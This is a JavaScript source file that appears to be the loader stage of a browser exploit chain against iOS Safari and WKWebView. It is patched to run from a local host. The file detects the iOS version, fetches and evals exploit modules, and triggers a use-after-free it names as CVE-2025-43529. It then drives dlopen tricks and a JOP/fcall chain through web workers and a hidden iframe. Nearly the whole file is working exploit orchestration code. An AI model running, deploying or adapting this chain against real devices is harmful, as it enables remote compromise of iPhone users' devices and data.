// rce_loader.js — DarkSword RCE loader (patched for local hosting)
// Original: https://github.com/htimesnine/DarkSword-RCE
// Changes vs original:
//   1. localHost computed dynamically from the page URL (was hardcoded cdncounter.net)
//   2. Correct worker filename: rce_worker.js (repo name) instead of rce_worker_18.4.js
//   3. print() logs to console + optional UI hook instead of XHR to cdncounter.net
//   4. Stage reporting via window.onDarkSwordStage (set by index.html)
//   5. Version gate: warns when the iOS build has no offsets in rce_module.js
// All exploit logic is byte-for-byte identical to the original.

var SERVER_LOG = false; // no server logging — everything is local now
let logStart = new Date().getTime();
let logEntryID = 0;
var offsets = {};
var slide;
var chipset;
var device_model;

// --- dynamic host: directory of this script ---
var localHost = (function () {
    try {
        // when loaded via <script src>, document.currentScript works
        if (document.currentScript && document.currentScript.src) {
            return new URL('.', document.currentScript.src).href.replace(/\/$/, '');
        }
    } catch (e) {}
    // fallback: directory of the top page
    return location.origin + location.pathname.replace(/\/[^/]*$/, '');
})();

// --- UI hook (set by index.html before loading this script) ---
function reportStage(stage, status, detail) {
    try {
        if (window.onDarkSwordStage) window.onDarkSwordStage(stage, status, detail || '');
    } catch (e) {}
}

function print(x, reportError = false, dumphex = false) {
    let out = ('[' + (new Date().getTime() - logStart) + 'ms] ').padEnd(10) + x;
    console.log(out);
    reportStage('log', 'info', String(x));
    // Paper trail: the original chain never posts messages to the page, so
    // mirror every log line into window.__dsLog for the UI evidence panel.
    try {
        (window.__dsLog = window.__dsLog || []).push(String(x));
        if (window.__dsLog.length > 2000) window.__dsLog.shift();
    } catch (e) {}
}

function redirect() {
    // original redirected to cdncounter.net/404.html — we just stop
    reportStage('done', 'info', 'chain finished');
}

function getJS(fname, method = 'GET') {
    try {
        let url = fname;
        if (!/^https?:\/\//.test(url)) {
            // resolve against localHost, handling both '/file.js' and 'file.js'
            url = localHost + '/' + String(fname).replace(/^\//, '');
        }
        let xhr = new XMLHttpRequest();
        xhr.open("GET", url + (url.indexOf('?') === -1 ? '?t=' + Date.now() : ''), false);
        xhr.send(null);
        if (xhr.status !== 200) {
            print("getJS: HTTP " + xhr.status + " for " + url, true);
            return '';
        }
        return xhr.responseText;
    } catch (e) {
        print("got error in getJS: " + e, true);
        return '';
    }
}

const signal = new Uint8Array(8);
const dlopen_worker = `(() => {
  self.onmessage = function (e) {
    const {
      type,
      data
    } = e.data;
    switch (type) {
      case 'init':
        const canvas = new OffscreenCanvas(1, 1);
        globalThis[0] = data;
        createImageBitmap(canvas).then(bitmap => {
          globalThis[1] = bitmap;
          self.postMessage(null);
        });
        break;
      case 'dlopen':
        globalThis[1].close();
        break;
    }
  };
})();`;
const dlopen_worker_blob = new Blob([dlopen_worker], { type: 'application/javascript' });
const dlopen_worker_url = URL.createObjectURL(dlopen_worker_blob);

const ios_version = (function () {
    let version = /iPhone OS ([0-9_]+)/g.exec(navigator.userAgent)?.[1];
    if (version) {
        return version.split('_').map(part => parseInt(part));
    }
})();

// --- version gate: which builds does rce_module.js actually support? ---
const SUPPORTED = ['18,4', '18,4,1', '18,5', '18,6', '18,6,1', '18,6,2'];
const versionKey = ios_version ? ios_version.join(',') : null;
const is186 = (versionKey === '18,6' || versionKey === '18,6,1' || versionKey === '18,6,2');

if (!ios_version) {
    reportStage('detect', 'fail', 'Not an iPhone / no iOS version in UA. Chain needs real iOS Safari or WKWebView.');
} else if (!is186 && SUPPORTED.indexOf(versionKey) === -1) {
    reportStage('detect', 'warn',
        'iOS ' + versionKey + ' has NO offsets in rce_module.js (supported: 18.4, 18.4.1, 18.5, 18.6, 18.6.1, 18.6.2). ' +
        'The UAF may still trigger, but offset resolution will fail. Update iOS or add your build offsets.');
} else {
    reportStage('detect', 'ok', 'iOS ' + versionKey + ' — supported');
}

let workerCode = "";
if (is186)
    workerCode = getJS('rce_worker_18.6.js');
else
    workerCode = getJS('rce_worker.js'); // FIX: repo file is rce_worker.js, not rce_worker_18.4.js

if (!workerCode) {
    reportStage('load', 'fail', 'Could not load worker script (rce_worker.js). Check all files are in the same directory.');
} else {
    // Runtime patch (file on disk stays original): the worker builds URLs as
    // host + "/" + fname, and it calls getJS('/sbx0_main_18.4.js') with a leading
    // slash -> double slash. Normalize so any static host works.
    // The replace target is whitespace-insensitive (indentation may differ).
    var patched = workerCode.replace(
        /url\s*=\s*host\s*\+\s*"\s*\/\s*"\s*\+\s*fname\s*;/,
        'url = host + "/" + String(fname).replace(/^\\/+/, "");'
    );
    if (patched === workerCode)
        print('WARN: worker URL patch target not found — sbx0 load may 404', true);
    workerCode = patched;
}

let workerBlob = new Blob([workerCode], { type: 'text/javascript' });
let workerBlobUrl = URL.createObjectURL(workerBlob);

(() => {
    function doRedirect() {
        redirect();
    }
    function main() {
        const randomValues = new Uint32Array(32);
        const begin = Date.now();
        const origin = location.origin;
        const worker = new Worker(workerBlobUrl);
        const dlopen_workers = [];
        async function prepare_dlopen_workers() {
            for (let i = 1; i <= 2; ++i) {
                const worker = new Worker(dlopen_worker_url);
                dlopen_workers.push(worker);
                await new Promise(r => {
                    worker.postMessage({
                        type: 'init',
                        data: 0x11111111 * i
                    });
                    worker.onmessage = r;
                });
            }
        }
        const iframe = document.createElement('iframe');
        iframe.srcdoc = '';
        iframe.style.height = 0;
        iframe.style.width = 0;
        document.body.appendChild(iframe);
        async function message_handler(e) {
            const data = e.data;
            switch (data.type) {
                case 'redirect':
                    {
                        doRedirect();
                        break;
                    }
                case 'prepare_dlopen_workers':
                    {
                        reportStage('stage2', 'ok', 'Worker escape: primitives transferred');
                        await prepare_dlopen_workers();
                        worker.postMessage({
                            type: 'dlopen_workers_prepared'
                        });
                        break;
                    }
                case 'trigger_dlopen1':
                    {
                        reportStage('stage2', 'info', 'dlopen #1 (TextToSpeech)');
                        dlopen_workers[0].postMessage({
                            type: 'dlopen'
                        });
                        worker.postMessage({
                            type: 'check_dlopen1'
                        });
                        break;
                    }
                case 'trigger_dlopen2':
                    {
                        reportStage('stage2', 'info', 'dlopen #2 + interposing');
                        dlopen_workers[1].postMessage({
                            type: 'dlopen'
                        });
                        worker.postMessage({
                            type: 'check_dlopen2'
                        });
                        break;
                    }
                case 'sign_pointers':
                    {
                        reportStage('stage2', 'ok', 'fcall/JOP chain ready');
                        iframe.contentDocument.write('1');
                        worker.postMessage({
                            type: 'setup_fcall'
                        });
                        break;
                    }
                case 'slow_fcall':
                    {
                        iframe.contentDocument.write('1');
                        worker.postMessage({
                            type: 'slow_fcall_done'
                        });
                        break;
                    }
                default:
                    {
                        break;
                    }
            }
        }
        worker.onmessage = message_handler;
        try {
            let rceCode = "";
            if (is186)
                rceCode = getJS('rce_module_18.6.js');
            else
                rceCode = getJS('rce_module.js');

            if (!rceCode) {
                reportStage('load', 'fail', 'Could not load rce_module.js');
                return;
            }
            reportStage('load', 'ok', 'Exploit modules loaded');
            try {
                eval(rceCode);
            } catch (e) {
                print("Got exception while running rce: " + e, true);
            }
            let desiredHost = "";
            desiredHost = localHost;
            if (is186) {
                reportStage('stage1', 'info', 'iOS 18.6 path: ImageBitmap UAF');
                worker.postMessage({
                    type: 'stage1_rce',
                    desiredHost,
                    randomValues,
                    SERVER_LOG
                });
            } else {
                reportStage('stage1', 'info', 'CVE-2025-43529 UAF attempt...');
                var attempt = new check_attempt();
                attempt.start().then((result) => {
                    if (!result) {
                        print("Retrying", true);
                        attempt.start().then((result) => {
                            if (!result) {
                                reportStage('stage1', 'fail', 'UAF did not trigger after 2 attempts (Failed RCE). On unsupported iOS builds this is expected.');
                            } else {
                                reportStage('stage1', 'ok', 'UAF triggered, primitives built');
                                worker.postMessage({
                                    type: 'stage1',
                                    begin,
                                    origin,
                                    ios_version,
                                    offsets,
                                    slide,
                                    chipset,
                                    device_model,
                                    desiredHost,
                                    SERVER_LOG
                                });
                            }
                        });
                    } else {
                        reportStage('stage1', 'ok', 'UAF triggered, primitives built');
                        worker.postMessage({
                            type: 'stage1',
                            begin,
                            origin,
                            ios_version,
                            offsets,
                            slide,
                            chipset,
                            device_model,
                            desiredHost,
                            SERVER_LOG
                        });
                    }
                }).catch((e) => {
                    // On iOS 18.2 (build 22C152) the offset tables in rce_module.js
                    // have no entry -> linkedit_to_device[...] is undefined ->
                    // TypeError here. Surface it instead of swallowing.
                    reportStage('stage1', 'fail', 'Exception in stage1: ' + (e && e.message ? e.message : e) +
                        (versionKey && SUPPORTED.indexOf(versionKey) === -1 ?
                            ' (most likely: no offsets for iOS ' + versionKey + ' — update iOS to 18.4+)' : ''));
                });
            }
        } catch (e) {
            reportStage('stage1', 'fail', 'Exception: ' + (e && e.message ? e.message : e));
        }
    }
    main();
})();
